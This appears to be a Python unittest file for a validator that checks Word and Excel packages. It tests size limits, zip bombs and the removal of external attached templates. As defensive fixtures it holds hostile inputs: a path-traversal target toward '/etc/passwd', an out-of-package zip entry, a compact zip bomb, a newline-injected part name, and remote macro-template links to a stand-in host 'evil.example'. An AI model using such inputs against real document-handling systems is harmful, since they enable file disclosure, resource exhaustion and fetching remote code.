    def test_layout_and_damage(self):
        self.refused("unsupported_layout", word(**{DOC_RELS: word_doc_rels(
            ("rId9", "image", "../../../etc/passwd.png"))}))
        self.refused("broken", word(**{"word/header1.xml": "<w:hdr"}))
        self.refused("broken", word(**{DOC_RELS: word_doc_rels(("rId9", "image",
                                                                "media/missing.png"))}))
        self.refused("broken", word(**{"word/_rels/gone.xml.rels": rels()}))
        # Two parts whose names differ only in case.
        parts = word_parts()
        parts["WORD/document.xml"] = word_body().replace("{{datum}}", "other")
        self.refused("broken", build(parts))
        # A zip entry that climbs out of the package.
        parts = word_parts()
        parts["../evil.xml"] = "<x/>"
        self.refused("broken", build(parts))

    def test_size_limits_and_zip_bombs(self):
        small = g.Limits(max_bytes=len(book()) - 1, max_entries=100, max_part=10 ** 6,
                         max_total=10 ** 7)
        self.refused("too_large", book(), limits=small)
        self.refused("too_large", book(), limits=g.Limits(10 ** 7, 5, 10 ** 6, 10 ** 7))
        # A few kilobytes that unpack past the limits.
        bomb = book(**{"xl/sharedStrings.xml": "<sst %s>%s</sst>" % (S_NS, " " * (33 << 20))})
        self.assertLess(len(bomb), 200 * 1024)
        self.refused("too_large", bomb)
        self.refused("too_large", book(), limits=g.Limits(10 ** 7, 100, 10 ** 6, 2000))

    def test_codes_are_stable_and_detail_is_loggable(self):
        try:
            g.check(word(**{"word/x\n.xml": "<x/>"}))
        except g.OoxmlInvalid as e:
            self.assertEqual(e.code, "unsupported_content")
            self.assertNotIn("\n", e.detail)
            self.assertLessEqual(len(e.detail), 200)
        # The template frame raises the same exception type.
        self.assertIs(templates.TemplateInvalid, g.OoxmlInvalid)


class AttachedTemplateTest(unittest.TestCase):
    """Word's external attached template passes, is told and never kept."""

    SETTINGS_RELS = "word/_rels/settings.xml.rels"
    TARGETS = ("file:///C:/Users/anna/AppData/Roaming/Microsoft/Templates/Arculat.dotx",
               "\\\\fajlszerver\\sablonok\\Arculat.dotx", "https://sablon.example/t.dotm")

    def with_template(self, target, settings_inner='<w:attachedTemplate r:id="rId1"/>',
                      extra_rels=()):
        return word(**{
            "word/settings.xml": '<w:settings %s>%s<w:defaultTabStop w:val="708"/></w:settings>'
                                 % (W_NS, settings_inner),
            self.SETTINGS_RELS: rels(("rId1", "attachedTemplate", target, True), *extra_rels)})

    def test_an_external_attached_template_is_told_and_dropped(self):
        for target in self.TARGETS:
            pkg = g.check(self.with_template(target), "docx")
            self.assertEqual(pkg.notices, [{"code": "attached_template_removed",
                                            "detail": target}])
            self.assertIn(pkg.notices[0]["code"], g.NOTICES)
            # The box never sees it as a relationship to follow.
            self.assertEqual(pkg.rels("word/settings.xml"), [])
            out = g.check(pkg.rebuild(), "docx")
            self.assertEqual(out.notices, [])
            self.assertNotIn(b"attachedTemplate", out.data("word/settings.xml"))
            self.assertNotIn(b"attachedTemplate", out.data(self.SETTINGS_RELS))
            self.assertIn(b"defaultTabStop", out.data("word/settings.xml"))
            self.assertEqual(out.data("word/document.xml"), pkg.data("word/document.xml"))

    def test_a_filler_s_own_settings_lose_it_too(self):
        pkg = g.check(self.with_template(self.TARGETS[0]), "docx")
        settings = ('<w:settings %s><w:attachedTemplate r:id="rId1"/><w:evenAndOddHeaders/>'
                    '</w:settings>') % W_NS
        out = g.check(pkg.rebuild({"word/settings.xml": settings}), "docx")
        self.assertEqual(out.notices, [])
        self.assertIn(b"evenAndOddHeaders", out.data("word/settings.xml"))
        self.assertNotIn(b"attachedTemplate", out.data("word/settings.xml"))

    def test_the_stored_copy(self):
        raw = self.with_template(self.TARGETS[1])
        stored, pkg, notices = g.stored_copy(raw, "docx", name="Arculat.dotx")
        self.assertEqual([n["code"] for n in notices], ["attached_template_removed"])
        self.assertEqual(pkg.notices, [])
        self.assertNotIn(b"fajlszerver", stored)
        plain = word()
        self.assertIs(g.stored_copy(plain, "docx")[0], plain)

    def test_the_detail_is_loggable(self):
        pkg = g.check(self.with_template("file:///C:/x&#10;y/" + "a" * 300 + ".dotx"))
        detail = pkg.notices[0]["detail"]
        self.assertNotIn("\n", detail)
        self.assertLessEqual(len(detail), 120)

    def test_every_other_external_relationship_is_still_refused(self):
        cases = (
            # Another external relationship next to it.
            ("linked_content", self.with_template(self.TARGETS[2], extra_rels=(
                ("rId2", "hyperlink", "file:///c:/x.docx", True),))),
            ("external_data", self.with_template(self.TARGETS[2], extra_rels=(
                ("rId2", "mailMergeSource", "c:/adatok.xlsx", True),))),
            # An attached template anywhere but the settings, or inside the package.
            ("linked_content", word(**{DOC_RELS: word_doc_rels(
                ("rId9", "attachedTemplate", "https://x/t.dotm", True))})),
            ("linked_content", word(**{"word/_rels/settings.xml.rels": rels(
                ("rId1", "attachedTemplate", "../t.dotx"))})),
            ("linked_content", word(**{DOC_RELS: word_doc_rels(
                ("rId9", "image", "https://x/logo.png", True))})))
        for code, blob in cases:
            with self.assertRaises(g.OoxmlInvalid) as caught:
                g.check(blob, "docx")
            self.assertEqual(caught.exception.code, code, caught.exception)

    def test_the_word_frame_tells_it_and_keeps_its_behaviour(self):
        frame = templates.read_docx_frame(templates_test.word_file())
        self.assertEqual(frame.notices, [{"code": "attached_template_removed",
                                          "detail": "http://evil.example/t.dotm"}])
        stored = frame.package("", templates.frame_core("t"))
        self.assertNotIn(b"evil.example", stored)
        self.assertEqual(templates.read_docx_frame(stored).notices, [])


if __name__ == "__main__":
    unittest.main()
